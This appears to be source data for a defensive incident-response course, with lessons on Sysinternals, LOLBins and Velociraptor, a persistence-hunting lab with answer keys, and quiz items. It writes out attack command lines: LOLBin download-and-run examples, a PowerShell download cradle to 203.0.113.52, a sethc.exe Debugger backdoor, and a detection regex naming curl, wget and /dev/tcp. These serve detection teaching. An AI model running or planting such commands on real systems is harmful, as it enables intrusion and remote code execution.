<p><strong>Process Monitor (Procmon)</strong> records live file system, registry, process and network activity. It produces millions of events per minute, so you always filter: <code>Process Name is msedgeupd.exe</code>, or <code>Operation is RegSetValue</code>, or <code>Path contains \\CurrentVersion\\Run</code>. Two investigation uses: watching what a suspicious program writes, and finding DLL hijack opportunities by filtering on <code>Result is NAME NOT FOUND</code> and <code>Path ends with .dll</code>. Procmon can also log the boot process to catch persistence that runs before you can log on.</p>
<p><strong>Sigcheck</strong> checks signatures, version information and VirusTotal results from the command line. <code>sigcheck64 -u -e -s C:\\ProgramData</code> lists unsigned executables anywhere under ProgramData. With <code>-v</code> it adds VirusTotal results (with <code>-u</code> it then shows files that are unknown to VirusTotal or have detections), and <code>-h</code> adds hashes.</p>
<p><strong>TCPView</strong> lists every TCP and UDP endpoint with its owning process, local and remote address, and state. New connections flash green and closing ones red. <code>tcpvcon</code> is the command-line version.</p>

<h4>Suspicious process traits</h4>
<p>Most malicious processes give themselves away with one or more of these traits. Learn the normal baseline first:</p>
<table>
<tr><th>Process</th><th>Normal parent</th><th>Normal path</th><th>Other normal traits</th></tr>
<tr><td>svchost.exe</td><td>services.exe</td><td>C:\\Windows\\System32</td><td>Always has <code>-k &lt;group&gt;</code>; many instances</td></tr>
<tr><td>services.exe</td><td>wininit.exe</td><td>C:\\Windows\\System32</td><td>One instance</td></tr>
<tr><td>lsass.exe</td><td>wininit.exe</td><td>C:\\Windows\\System32</td><td>One instance; no children</td></tr>
<tr><td>explorer.exe</td><td>userinit.exe, which exits, so the parent shows as non-existent</td><td>C:\\Windows</td><td>One per logged-on user</td></tr>
<tr><td>rundll32.exe</td><td>Varies</td><td>C:\\Windows\\System32 or SysWOW64</td><td>Loads a DLL from System32 or Program Files</td></tr>
</table>
<ul>
<li><strong>Wrong parent:</strong> <code>svchost.exe</code> whose parent is <code>explorer.exe</code>; <code>cmd.exe</code> or <code>powershell.exe</code> under <code>WINWORD.EXE</code>, <code>w3wp.exe</code> or <code>sqlservr.exe</code>.</li>
<li><strong>Wrong path:</strong> a system process name running from <code>C:\\Users\\Public</code>, <code>AppData</code>, <code>ProgramData</code> or <code>Temp</code>. Be careful: some legitimate software, such as OneDrive and Teams, installs per-user under <code>AppData\\Local</code>. A path is suspicious when it does not match where <em>that</em> program belongs.</li>
<li><strong>Masquerading names</strong> (T1036): <code>svch0st.exe</code> (zero for o), <code>scvhost.exe</code>, <code>lsasss.exe</code>, <code>explorer.exe</code> outside <code>C:\\Windows</code>, or real names in fake folders such as <code>C:\\Windows\\System32\\Tasks\\svchost.exe</code>.</li>
<li><strong>Unsigned or "Not verified"</strong> while claiming to be Microsoft in its version information. Real Windows binaries are signed.</li>
<li><strong>Odd command lines:</strong> <code>-enc</code>, <code>-w hidden</code>, <code>-nop</code>, URLs, or DLL paths in user folders.</li>
<li><strong>Network activity from processes that should not have any</strong>, such as <code>rundll32.exe</code>, <code>notepad.exe</code> or <code>regsvr32.exe</code> talking to the internet.</li>
</ul>

<h4>LOLBins: living off the land</h4>
<p>A <strong>LOLBin</strong> (living-off-the-land binary) is a legitimate, Microsoft-signed program that attackers abuse so their activity looks normal and passes allow-listing. The community LOLBAS project catalogs them. The ones you will see most:</p>
<table>
<tr><th>Binary</th><th>Abuse pattern</th><th>ATT&amp;CK</th></tr>
<tr><td>rundll32.exe</td><td><code>rundll32.exe C:\\Users\\x\\AppData\\...\\evil.dll,Start</code> runs an exported function from any DLL</td><td>T1218.011</td></tr>
<tr><td>regsvr32.exe</td><td><code>regsvr32 /s /n /u /i:http://host/file.sct scrobj.dll</code> fetches and runs a remote script</td><td>T1218.010</td></tr>
<tr><td>mshta.exe</td><td><code>mshta http://host/page.hta</code> runs HTML Application script code</td><td>T1218.005</td></tr>
<tr><td>certutil.exe</td><td><code>certutil -urlcache -split -f http://host/a.exe a.exe</code> downloads; <code>certutil -decode</code> decodes Base64 payloads</td><td>T1105, T1140</td></tr>
<tr><td>bitsadmin.exe</td><td><code>bitsadmin /transfer job /download http://host/a.exe C:\\path\\a.exe</code> downloads with the BITS service; BITS jobs can also persist</td><td>T1197</td></tr>
</table>
<p>Because LOLBins are signed, signature checks will never flag them. You judge them by parent, command line and network behavior.</p>

<h4>How to work a suspect host</h4>
<ol>
<li><strong>Volatile first:</strong> process tree with command lines, network connections, logged-on users. Save them with timestamps.</li>
<li><strong>Autostart second:</strong> full Autoruns export with signatures and hashes, filters off.</li>
<li><strong>Filter smart:</strong> start with "Not verified" entries and VirusTotal hits, then read every Task, WMI, Image Hijack and Winlogon entry by hand.</li>
<li><strong>Tie each finding together:</strong> each persistence entry should match a running process, a file, a connection or a log event. A finding with two independent pieces of evidence is solid.</li>
<li><strong>Build the timeline:</strong> the Autoruns Time column (registry key or file timestamp) and event IDs 7045, 4698 and Sysmon 13 give you when each piece was planted.</li>
<li><strong>Do not clean up yet.</strong> Deleting one Run key while three other mechanisms survive just tells the attacker you are watching. Document everything, scope other hosts (tomorrow's lesson), then remove all of it at once during containment.</li>
</ol>
<div class="callout"><strong>Exam tip:</strong> CySA+ scenarios often give you a process list and ask which entry is malicious. Check name spelling, path, parent and signature in that order. A Microsoft-signed binary with a strange parent or command line is a LOLBin being abused; an unsigned file claiming to be Microsoft is masquerading.</div>
` },
      lab: {
        title: 'Five planted persistence mechanisms on KST-ENG-WS-007',
        intro: `<p>Monday 2027-02-22, 08:31 CST. KST-ENG-WS-007 (10.10.30.57, user <code>bwells</code>) is yours. Five malicious autostart entries are planted on it. Find all five and tie each one to a process, a file, a connection or a log event, using three in-site tools:</p>
<ul>
<li><strong>Kestrel EDR</strong> (scenario: KST-ENG-WS-007): the threat under Incidents &gt; Threats and the host's Storyline (process tree), Timeline, Network, Persistence (an Autoruns-style view with a "Hide Microsoft-signed entries" filter) and Remote Shell tabs.</li>
<li><strong>A live response PowerShell session</strong> on the host (Kestrel Terminal) with the Sysinternals command-line tools in <code>C:\\IR</code>: <code>autorunsc64</code> to export every autostart entry and <code>sigcheck64</code> to check signatures and VirusTotal results. <code>Import-Csv</code>, <code>Where-Object</code> and <code>Group-Object</code> do the filtering.</li>
<li><strong>CyberChef</strong> for the encoded PowerShell command.</li>
</ul>
<p>Autoruns times are local (CST). The EDR shows UTC or local time at your choice. The Kestrel software list for Engineering includes 7-Zip and HydroCalc (a pump hydraulics package whose license manager is not code-signed). Both are approved. Today is document-only: do not kill, quarantine or isolate anything.</p>`,
        tools: [
          { id: 'edr', scenario: 'w07-ws007', view: 'host', host: 'KST-ENG-WS-007', label: 'Open KST-ENG-WS-007 in Kestrel EDR' },
          { id: 'terminal', scenario: 'w07-ws007-ps', label: 'Open the live response shell (autorunsc64, sigcheck64)' },
          { id: 'decoder', scenario: 'scratch', label: 'Open CyberChef' }
        ],
        search: { datasets: ['w07-kst-eng-ws-007-autoruns-2027-02-22'], query: '| inputlookup kst_eng_ws_007_autoruns_2027_02_22 | stats count by Category | sort - count', earliest: '02/22/2027:00:00:00', latest: '02/23/2027:00:00:00' },
        files: [
          { name: 'kst-eng-ws-007-autoruns-2027-02-22.csv', path: 'data/labs/w07/kst-eng-ws-007-autoruns-2027-02-22.csv', note: 'Marcus\'s 08:31 CST autorunsc export, 97 entries (the same rows your own autorunsc64 run produces). Opens in Kestrel Search as a lookup table.' }
        ],
        steps: [
          { text: 'In the live response shell, read C:\\IR\\README.txt, then export every autostart entry with signatures, hashes and VirusTotal results: autorunsc64 -accepteula -nobanner -a * -c -h -s -v -vt > C:\\IR\\autoruns.csv. Count the entries per Category with Import-Csv and Group-Object so you know the shape of a normal export.', min: 6 },
          { text: 'Filter the export with Where-Object to entries whose Signer does not start with "(Verified)". Decide for each one whether it is approved software or malicious, using the approved list in the intro. Answer task 6.', min: 6 },
          { text: 'Read every Tasks, WMI and Image Hijacks entry with Format-List, including the Launch String, and confirm with Get-ScheduledTask, Get-CimInstance -Namespace root\\subscription and Get-ItemProperty. Then run autorunsc64 again with -m and note which of your findings disappear. Answer tasks 1 to 5 and 7.', min: 12 },
          { text: 'Copy the Base64 after -enc from the suspicious task into CyberChef (From Base64, then Decode text with UTF-16LE). Answer task 8.', min: 5 },
          { text: 'In Kestrel EDR, open the rundll32.exe threat and walk the host\'s Storyline (process tree). For each malicious entry, find the process it started and write down its parent, path and signer, and which of those is wrong. Answer task 9.', min: 10 },
          { text: 'Open the Network tab (or run netstat -ano in the shell) and list every process talking to an outside IP. Answer task 10.', min: 5 },
          { text: 'Run sigcheck64 -nobanner -v -vt on the files behind the unsigned entries, and sigcheck64 -nobanner -u -e -s on C:\\ProgramData and C:\\Users\\bwells. Note what each unsigned file claims to be. Answer task 11.', min: 6 },
          { text: 'In the EDR timeline, filter on 2027-02-19 between 21:40 and 22:15 UTC. Record which process created each mechanism and when, in UTC and CST, for your ticket.', min: 8 }
        ],
        tasks: [
          { q: 'What is the value name of the malicious Run key entry?', accept: ['MicrosoftEdgeUpdateCore'], hint: 'Category Logon in your autorunsc export (or Get-ItemProperty on the HKCU Run key). Compare the image path with where Edge Update really lives.', explain: 'MicrosoftEdgeUpdateCore in the HKCU Run key launches msedgeupd.exe from AppData\\Local. The real Edge updater is MicrosoftEdgeUpdate.exe under C:\\Program Files (x86)\\Microsoft\\EdgeUpdate, and it is started by a service and a scheduled task, not a Run key. The file is unsigned and VirusTotal shows 27/72. T1547.001.' },
          { q: 'What is the name of the malicious service?', accept: ['WinDefendSvcHost'], hint: 'Category Services, Signer starts with (Not verified). The EDR Persistence tab shows the same entry.', explain: 'WinDefendSvcHost runs C:\\ProgramData\\WinSvc\\svch0st.exe as SYSTEM. The name imitates the real WinDefend service, the file name swaps a zero for the o in svchost, and it lives in ProgramData instead of System32. Sigcheck shows it unsigned while claiming to be Microsoft, with 41/72 detections. T1543.003 plus T1036 masquerading.' },
          { q: 'What is the name of the malicious scheduled task (the last part of the task path is enough)?', accept: ['WinSAT_Refresh', '\\Microsoft\\Windows\\Maintenance\\WinSAT_Refresh', 'Microsoft\\Windows\\Maintenance\\WinSAT_Refresh'], hint: 'Its image is Microsoft-signed. Read the Launch String of every Tasks entry, or run Get-ScheduledTask.', explain: '\\Microsoft\\Windows\\Maintenance\\WinSAT_Refresh runs powershell.exe -nop -w hidden -enc. The Base64 decodes to IEX (New-Object Net.WebClient).DownloadString(\'https://203.0.113.52/s\'), a download-and-run cradle. It hides in the Microsoft folder with a maintenance-sounding name, and the Microsoft filter would hide it because powershell.exe is signed. T1053.005 with T1059.001.' },
          { q: 'What is the name of the malicious WMI entry?', accept: ['WinUpdMonitor'], hint: 'Category WMI, or Get-CimInstance -Namespace root\\subscription -ClassName CommandLineEventConsumer.', explain: 'WinUpdMonitor is a WMI event consumer that runs mshta.exe against http://203.0.113.52/u.hta. mshta is a signed LOLBin, so only the Launch String gives it away. T1546.003 with T1218.005.' },
          { q: 'Which program has an Image File Execution Options Debugger hijack set on it?', accept: ['sethc.exe', 'sethc', 'sticky keys'], hint: 'Category Image Hijacks. Confirm the Debugger value with Get-ItemProperty or reg query in the EDR Remote Shell tab.', explain: 'The IFEO Debugger value for sethc.exe points to cmd.exe. Pressing Shift five times at the logon or RDP logon screen now opens a SYSTEM command prompt without any credentials. T1546.008.' },
          { q: 'How many entries in the whole export have a Signer that starts with "(Not verified)"?', accept: ['4', 'four'], hint: '(Import-Csv C:\\IR\\autoruns.csv | Where-Object { $_.Signer -like \'(Not verified)*\' }).Count', explain: 'Four: MicrosoftEdgeUpdateCore, 7-Zip, HydroCalcLM and WinDefendSvcHost. Two are approved software that simply is not code-signed, and two are malicious. Unsigned is a reason to look, not a verdict.' },
          { q: 'How many of the five malicious entries have an image signed by Microsoft (and so could disappear when "Hide Microsoft entries" is on)?', accept: ['3', 'three'], hint: 'Run autorunsc64 with -m (or turn on "Hide Microsoft-signed entries" in the EDR Persistence tab) and count which of your five findings disappear.', explain: 'Three: the WinSAT_Refresh task (powershell.exe), the WinUpdMonitor WMI consumer (mshta.exe) and the sethc.exe IFEO hijack (cmd.exe). All three abuse signed Windows binaries. If you had relied on the Microsoft filter, you would have found only two of five.' },
          { q: 'Decode the -enc argument of the malicious scheduled task. What URL does it download from?', accept: ['https://203.0.113.52/s', 'hxxps://203.0.113.52/s', 'hxxps://203[.]0[.]113[.]52/s', '203.0.113.52/s'], hint: 'CyberChef: From Base64, then Decode text with UTF-16LE (1200).', explain: 'The command decodes to IEX (New-Object Net.WebClient).DownloadString(\'https://203.0.113.52/s\'): download a script from the attacker\'s server and run it in memory. PowerShell -enc always takes UTF-16LE text, which is why a plain Base64 decode shows a null byte between every character.' },
          { q: 'What is the PID of the process that was started by the malicious scheduled task?', accept: ['6904'], hint: 'In the EDR Storyline tab, look under the svchost.exe instance running the Schedule service.', explain: 'powershell.exe PID 6904 is a child of svchost.exe PID 1388 (-k netsvcs -p -s Schedule), the Task Scheduler host, and its command line matches the WinSAT_Refresh Launch String.' },
          { q: 'Which outside IP address do the malicious processes on the Network tab connect to?', accept: ['203.0.113.52'], hint: 'EDR Network tab, or netstat -ano in the live response shell.', explain: 'rundll32.exe (7044), svch0st.exe (4312) and powershell.exe (6904) all hold connections to 203.0.113.52, on 443 and 8443. The same IP appears in the decoded PowerShell and the WMI consumer, and the EDR timeline shows mshta.exe fetching u.hta from it at boot. One IP across all the mechanisms ties them to a single actor.' },
          { q: 'What VirusTotal detection ratio does Sigcheck report for svch0st.exe?', accept: ['41/72', '41 / 72', '41 of 72'], hint: 'sigcheck64 -nobanner -v -vt C:\\ProgramData\\WinSvc\\svch0st.exe', explain: 'Sigcheck reports 41/72 for svch0st.exe. Combined with "Verified: Unsigned" while claiming Company "Microsoft Corporation", it is confirmed malicious.' }
        ]
      },
      check: { questions: [
        { q: 'An analyst finds svchost.exe running from C:\\Users\\Public\\svchost.exe with explorer.exe as its parent and no -k argument. Which statement BEST describes it?', options: ['It is normal, because svchost.exe is a core Windows process that may run from any folder', 'It is masquerading: the path, parent and missing -k argument are all wrong for svchost.exe', 'It is a signed LOLBin being abused, because every svchost.exe is signed by Microsoft', 'It is a benign per-user copy of the service host that an installer placed in Public'], answer: 1, explain: 'Real svchost.exe runs from C:\\Windows\\System32, is started by services.exe, and always has a -k group. All three traits are wrong, so this is a malicious file using a trusted name (T1036). The LOLBin answer is tempting, but nothing says it is signed, and a signed LOLBin would still be in System32.' },
        { q: 'An analyst runs Autoruns with "Hide Microsoft Entries" on and finds nothing suspicious, but the EDR shows rundll32.exe loading a DLL from AppData at every logon. What is the MOST likely reason Autoruns missed it?', options: ['Autoruns cannot read scheduled tasks or WMI entries, so any task-based autostart is missed', 'The autostart entry launches rundll32.exe, which is Microsoft-signed, so the filter hid it', 'The DLL was deleted from AppData after it ran, so the entry no longer points to a file', 'Autoruns reads only HKLM locations, so per-user autostarts under HKCU are never listed'], answer: 1, explain: 'The filter hides entries whose image is Microsoft-signed. An entry whose image is rundll32.exe is hidden even though the DLL it loads is malicious. Turn the filter off and read the Launch String for Tasks, WMI, Image Hijacks and Winlogon.' },
        { q: 'A user-writable key HKCU\\Software\\Classes\\CLSID\\{GUID}\\InprocServer32 points to C:\\Users\\mreyes\\AppData\\Roaming\\thm.dll. The same CLSID under HKLM points to a DLL in System32. Which technique is this?', options: ['T1547.001 Registry Run Keys / Startup Folder', 'T1546.015 Component Object Model Hijacking', 'T1053.005 Scheduled Task', 'T1543.003 Windows Service'], answer: 1, explain: 'Windows checks HKCU before HKLM for COM registrations, so a per-user entry for an existing CLSID overrides the system one. The DLL then loads inside whatever trusted program uses that COM object. No admin rights are needed.' },
        { q: 'Which Windows event BEST shows that a new service was installed on a host, even when advanced auditing is not configured?', options: ['Security 4624', 'System 7045', 'Security 4688', 'System 6005'], answer: 1, explain: 'System 7045 ("A service was installed in the system") is logged by the Service Control Manager by default. Security 4697 records the same thing but only when the relevant audit policy is enabled. 4624 is a logon, 4688 a process creation, and 6005 the event log service starting.' },
        { q: 'A WMI permanent event subscription has a filter and a consumer, but the attack never fires. Which missing component is the MOST likely cause?', options: ['The __FilterToConsumerBinding', 'The ImagePath value of the service', 'The RunOnce key under HKCU', 'The Debugger value under IFEO'], answer: 0, explain: 'A subscription needs three parts: the __EventFilter (trigger), the consumer (action) and the __FilterToConsumerBinding that connects them. Without the binding, nothing runs. ImagePath belongs to services and Debugger to IFEO.' },
        { q: 'During triage an analyst finds an IFEO Debugger value set to C:\\Windows\\System32\\cmd.exe for utilman.exe. What does this give the attacker?', options: ['A keylogger running in the user session that captures the password at the next logon', 'A SYSTEM command prompt from the logon screen through the Ease of Access button', 'Persistence that runs only when the user opens Notepad from the Start menu', 'A scheduled task that starts cmd.exe at boot under the SYSTEM account'], answer: 1, explain: 'utilman.exe runs as SYSTEM from the logon screen. With the Debugger value set, Windows launches cmd.exe instead, giving a SYSTEM shell to anyone at the console or RDP logon screen, with no password (T1546.008).' },
        { q: 'EDR shows: certutil.exe -urlcache -split -f http://cdn-files.test/a.exe C:\\Users\\Public\\a.exe, parent cmd.exe, parent WINWORD.EXE. What is the BEST description?', options: ['A routine certificate revocation list check triggered when Word opened a signed file', 'A signed LOLBin used to download a file, launched from a Word document', 'Windows Update downloading a patch through the certificate utility on behalf of Office', 'A false positive, because certutil is signed by Microsoft and cannot be used for malware'], answer: 1, explain: 'certutil with -urlcache -split -f fetches a file from a URL (T1105). Word spawning cmd.exe spawning certutil is a classic malicious document chain. Being signed is exactly why attackers choose it, so the signature does not make it benign.' },
        { q: 'An analyst wants a list of every unsigned executable anywhere under C:\\ProgramData on a suspect host. Which command does this?', options: ['sigcheck64 -u -e -s C:\\ProgramData', 'autorunsc64 -a * -s -m -c > autoruns.csv', 'tcpvcon -a -c -n', 'procmon /Quiet /BackingFile C:\\IR\\pm.pml'], answer: 0, explain: 'Sigcheck with -e (executables only), -s (recurse) and -u (unsigned only, when VirusTotal is not used) lists unsigned executables. autorunsc only lists autostart entries, tcpvcon lists connections, and Procmon records activity.' },
        { q: 'Which Sysinternals tool is the BEST choice for watching which registry keys and files a suspicious process writes in real time?', options: ['Process Explorer', 'Process Monitor', 'Sigcheck', 'Autoruns'], answer: 1, explain: 'Process Monitor records live file system, registry, process and network operations, and its filters (Process Name, Operation, Path) narrow them to one process. Autoruns shows only the resulting autostart entries, not the activity.' },
        { q: 'An analyst confirms a malicious Run key on one host and the SOC suspects more persistence elsewhere. What should the analyst do FIRST?', options: ['Delete the Run key immediately so the malware cannot start at the next logon', 'Reimage the host from the gold image before the attacker can use the persistence', 'Document and preserve the evidence, then scope other hosts before removing anything', 'Upload the binary to VirusTotal to learn the malware family before anything else'], answer: 2, explain: 'Removing one mechanism while others survive warns the attacker and loses evidence. Preserve (export, hash, copy), scope with fleet hunting, then remove everything at once during containment. Uploading a live sample to VirusTotal can tip off the attacker; a hash lookup is safer.' }
      ] },
      submit: {
        prompt: 'Write the host findings section of the ticket for KST-ENG-WS-007. For each of the five malicious autostart entries give: mechanism, exact location and name, what it runs, the supporting evidence from the EDR Storyline, Network tab, Timeline or Sigcheck, the time it was planted and the process that planted it, and its ATT&CK technique ID. Then say what you would collect before anything is removed, and in what order you would remove the five mechanisms during containment and why.',
        minWords: 220,
        rubric: ['All five mechanisms identified with exact location, name and what each runs', 'Each finding backed by at least one piece of evidence beyond the Autoruns row', 'Correct ATT&CK technique ID for each mechanism', 'Planting times in order with the time zone stated', 'A defensible preserve-then-remove plan that removes everything at once']
      }
    },
    {
      n: 2,
      title: 'EDR, Velociraptor and fleet hunting',
      summary: 'Triage 10 EDR detections, then scope the intrusion with pivots, fleet search and stacking.',
      learn: { html: `
<p>Yesterday you proved that one host is compromised. The question every incident lead asks next is: <strong>where else?</strong> Answering it one machine at a time with Sysinternals does not scale past a handful of hosts. Today you learn the two tools that do scale: the EDR platform that already watches every Kestrel endpoint, and <strong>Velociraptor</strong>, a free and open-source tool that can ask the same forensic question of thousands of machines at once.</p>

<h4>EDR: what it is and what it gives you</h4>
<p><strong>Endpoint detection and response (EDR)</strong> is an agent on each host plus a central console. Traditional antivirus asks "is this file known bad?" EDR records what happens on the host and asks "is this behavior bad?" It has four jobs.</p>
<table>
<tr><th>Job</th><th>What it means</th><th>Analyst use</th></tr>
<tr><td>Telemetry</td><td>The agent streams events to the console: process starts with command lines and parents, file writes, registry changes, network connections, DLL loads, logons.</td><td>Search back in time: "which hosts ran a process named svch0st.exe in the last 30 days?"</td></tr>
<tr><td>Detection</td><td>Rules, behavioral models and indicator matches run over the telemetry and raise alerts, usually with a process tree ("storyline") attached.</td><td>Triage: read the tree, confirm or dismiss.</td></tr>
<tr><td>Response</td><td>Actions from the console: <strong>isolate host</strong> (network containment), kill process, quarantine file, block a hash across the fleet.</td><td>Containment in seconds, without anyone walking to the machine.</td></tr>
<tr><td>Live response (Remote Shell)</td><td>A remote shell on the host through the agent: list processes, pull files, run approved scripts and tools such as autorunsc.</td><td>Collect evidence from a remote laptop, as Marcus did yesterday.</td></tr>
</table>
<p><strong>Host isolation</strong> blocks all network traffic except the agent's connection to its console, so the attacker loses the host but you keep it. It is the fastest containment action a SOC has. It is also loud: the attacker's command-and-control channel drops immediately, and a careful actor watching several hosts will notice. That trade-off returns on Thursday.</p>
<p>EDR has limits you must know before you trust a clean result:</p>
<ul>
<li><strong>Coverage:</strong> a host without the agent produces no telemetry. At Kestrel, only about half of Plant 2's PCs have EDR and the OT jump hosts have none.</li>
<li><strong>Retention:</strong> full telemetry is often kept for a limited window, commonly a few weeks. Activity older than that is gone from the console.</li>
<li><strong>Depth:</strong> EDR records events as they happen. It does not usually parse things that were already on disk before the agent was installed, such as an old WMI subscription or a scheduled task XML. That is where a forensic collection tool helps.</li>
<li><strong>Tampering:</strong> attackers with admin rights try to stop or unload agents. An agent that stops reporting is itself an alert.</li>
</ul>
<p>You will also hear <strong>XDR</strong> (extended detection and response): EDR plus other sources (email, identity, cloud, network) correlated in one console. And you will meet <strong>Wazuh</strong>, an open-source platform whose agent collects logs, watches files for changes (file integrity monitoring), and raises rule-based alerts. You will read Wazuh alerts tomorrow on a Linux server.</p>

<h4>Velociraptor in one page</h4>
<p>Velociraptor is an open-source digital forensics and incident response (DFIR) tool. It has a <strong>server</strong> with a web console and a lightweight <strong>client</strong> (agent) on each endpoint. The client keeps an outbound HTTPS connection to the server and waits for work. Kestrel runs its Velociraptor server in the SOC's AWS VPC at 10.100.8.20, and the client is installed on all corporate Windows hosts and the Linux servers.</p>
<p>Everything Velociraptor does is written in <strong>VQL</strong> (Velociraptor Query Language), a language shaped like SQL. Instead of tables, VQL queries <strong>plugins</strong> that produce rows: <code>pslist()</code> returns running processes, <code>glob()</code> returns files that match a pattern, <code>netstat()</code> returns connections, <code>parse_evtx()</code> returns event log records, <code>wmi()</code> runs a WMI query.</p>
<pre class="data">SELECT Pid, Ppid, Name, Exe, CommandLine, Username
FROM pslist()
WHERE Name =~ "(?i)svch0st|mshta|rundll32"</pre>
<p><code>=~</code> is a regular-expression match, and <code>(?i)</code> makes it case-insensitive. This one query, run on a host, lists every process with any of those names.</p>
<pre class="data">SELECT OSPath, Size, Mtime
FROM glob(globs="C:/ProgramData/**/*.exe")
WHERE Mtime &gt; "2027-02-15"</pre>
<p>This finds executables written to ProgramData since 15 February. Note that VQL accepts forward slashes in Windows paths.</p>
<h4>Artifacts</h4>
<p>Nobody writes every query from scratch. An <strong>artifact</strong> is a named, reusable package of VQL with parameters and a description, written in YAML. Velociraptor ships with hundreds, and the community Artifact Exchange adds more. The ones you will use most:</p>
<table>
<tr><th>Artifact</th><th>What it returns</th></tr>
<tr><td>Windows.System.Pslist</td><td>Running processes: PID, parent PID, name, path, command line, user, start time, hash and signature details</td></tr>
<tr><td>Windows.Sysinternals.Autoruns</td><td>Runs autorunsc on the client and returns its rows, the same columns you used yesterday</td></tr>
<tr><td>Windows.Persistence.PermanentWMIEvents</td><td>WMI event filters, consumers and bindings in the subscription namespace</td></tr>
<tr><td>Windows.EventLogs.EvtxHunter</td><td>Event log records that match a search pattern across all EVTX files on the host</td></tr>
<tr><td>Windows.Network.Netstat</td><td>Network connections with owning process</td></tr>
<tr><td>Windows.KapeFiles.Targets</td><td>Copies of forensic files (event logs, registry hives, prefetch, $MFT and more): a triage package</td></tr>
<tr><td>Linux.Sys.BashHistory</td><td>Lines from users' <code>.bash_history</code> files</td></tr>
<tr><td>Linux.Sys.Crontab</td><td>Cron entries from system and user crontabs</td></tr>
</table>
<p>Inside VQL you can call an artifact like a plugin: <code>SELECT * FROM Artifact.Windows.System.Pslist() WHERE Name =~ "svch0st"</code>.</p>
<h4>A little more VQL</h4>
<p>Three more pieces cover most of what a Tier 1 or Tier 2 analyst writes by hand.</p>
<p><strong>LET</strong> stores a query result under a name so a later query can use it. <strong>foreach</strong> runs a second query once for every row of the first. Together they let you chain questions: "for every process running from ProgramData, give me its hash and signature".</p>
<pre class="data">LET suspects = SELECT Pid, Name, Exe FROM pslist()
               WHERE Exe =~ "(?i)ProgramData"

SELECT * FROM foreach(row=suspects, query={
  SELECT Pid, Name, Exe, hash(path=Exe).SHA256 AS SHA256,
         authenticode(filename=Exe).Trusted AS Signature
  FROM scope()
})</pre>
<p>Backslashes are special inside regular expressions, so for path matching analysts usually pick a distinctive folder name such as <code>"ProgramData"</code> rather than typing a full Windows path into the pattern.</p>
<p>The same ideas work on Linux clients. This query returns history lines that contain common download or reverse-shell commands from every user's bash history, using the built-in artifact:</p>
<pre class="data">SELECT * FROM Artifact.Linux.Sys.BashHistory()
WHERE Line =~ "curl|wget|/dev/tcp|base64 -d"</pre>
<p>You do not need to memorize syntax for the exam. You do need to read a short query and say what it returns, and to know that the same artifact can run on one host or a thousand.</p>
<h4>Reading an EDR alert</h4>
<p>Yesterday's alert on KST-ENG-WS-007 came from the EDR as a <strong>process tree</strong>, often called a storyline: each node is a process with its command line, and each edge is a parent starting a child. Read it from the top down and ask three questions at each node:</p>
<ol>
<li><strong>Should this parent start this child?</strong> <code>explorer.exe</code> starting an updater from AppData is odd; an updater starting <code>rundll32.exe</code> with a DLL in the same AppData folder is worse.</li>
<li><strong>What did this process touch?</strong> The EDR's file, registry and network events for the node show the Run key write, the DLL drop and the outbound connection.</li>
<li><strong>Is this the first time?</strong> Most EDR consoles show prevalence: how many hosts in the organization have ever run this hash or contacted this IP. A count of 1 is as telling as a VirusTotal score.</li>
</ol>
<p>Then use the EDR's search to turn each fact into a fleet question. The hash of <code>msedgeupd.exe</code>, the IP 203.0.113.52 and the service name <code>WinDefendSvcHost</code> each become a search across all endpoints. What the EDR cannot answer, because it predates the agent or is not an event (an old WMI subscription, a task XML on disk), you hand to Velociraptor.</p>

<h4>Collections and hunts</h4>
<ul>
<li>A <strong>collection</strong> runs one or more artifacts on <em>one</em> client. You open the client in the console, choose New Collection, pick artifacts and parameters, and launch. Use it to dig into a host you already suspect.</li>
<li>A <strong>hunt</strong> runs an artifact across <em>many</em> clients. You choose the artifact, then limit the scope by label (for example a label <code>engineering</code>) or operating system, set an expiry time, and start it. Every matching client that is online runs it immediately. Clients that are offline run it when they next connect, as long as the hunt has not expired. That matters for laptops that are shut in a bag overnight.</li>
</ul>
<p>Each hunt has resource controls: a CPU limit, a maximum number of rows and bytes, and a timeout. Set them. A hunt that hashes every file on 1,200 laptops at full CPU will be noticed by every user, and possibly by the attacker.</p>
<p>Results arrive per client with two extra columns, <code>ClientId</code> (such as <code>C.1c75f07300de6dbc</code>) and <code>Fqdn</code>. You can download them as CSV or JSON, or analyze them in a <strong>notebook</strong>, a VQL workspace attached to the hunt:</p>
<pre class="data">SELECT Fqdn, Pid, Ppid, Name, Exe, CommandLine
FROM source(artifact="Windows.System.Pslist")
WHERE Name =~ "svch0st"</pre>
<h4>Stacking: finding the odd one out</h4>
<p>The most useful fleet technique is <strong>stacking</strong>, also called frequency analysis or least frequency of occurrence. Count how many hosts have each value, then read the rare ones. On 10 engineering desktops, <code>svchost.exe</code> from <code>C:\\Windows\\System32</code> appears on all 10. A process that appears on only 1 to 3 hosts deserves a look.</p>
<p><code>count()</code> counts rows, and one host can run many copies of the same process (svchost.exe has dozens), so first reduce the results to one row per host, then count:</p>
<pre class="data">LET per_host = SELECT Fqdn, Name, Exe
  FROM source(artifact="Windows.System.Pslist")
  GROUP BY Fqdn, Name, Exe

SELECT Name, Exe, count() AS Hosts
FROM per_host
GROUP BY Name, Exe
ORDER BY Hosts</pre>
<p>Stacking works on anything: autorun entries by Launch String, services by ImagePath, scheduled tasks by command, cron lines. It is how you find what you did not know to search for. When hunt results land in the SIEM as a table, SPL does the same job: <code>| inputlookup hunt_pslist_2027_02_23 | stats dc(Fqdn) as hosts by Name, Exe | sort hosts</code>.</p>
<p>An EDR console stacks for you in two places. A <strong>hash pivot</strong> (click any SHA-256) lists every host where that file ran, was written or is registered to start, which is prevalence for one file. A <strong>fleet search</strong> over events or persistence entries (<code>type:logon AND src:10.10.30.57</code>, or the Persistence scope with <code>entry:WinDefendSvcHost</code>) answers "where else?" for one fact. Use stacking to find what is rare, then pivots and searches to follow each rare thing across the fleet.</p>
<p>Two cautions. Stacking finds rare things, not bad things: one engineer with a unique CAD plug-in is rare and benign. And an attacker who compromises every host looks common. Stack, then judge.</p>

<h4>Reading hunt results like an investigator</h4>
<p>Each artifact answers a different question, and the gaps between them are evidence:</p>
<ul>
<li><strong>Pslist</strong> shows what is running <em>now</em>. A process that crashed, finished, or was killed is invisible.</li>
<li><strong>Autoruns</strong> shows what is <em>configured</em> to run. A service whose file was quarantined still has its registry entry, and Autoruns flags the image as "File not found".</li>
<li><strong>Event logs</strong> show what <em>happened</em>: when the service was installed (7045), who logged on from where (4624), what the antivirus did (Microsoft Defender event 1116 for detection and 1117 for the action taken).</li>
</ul>
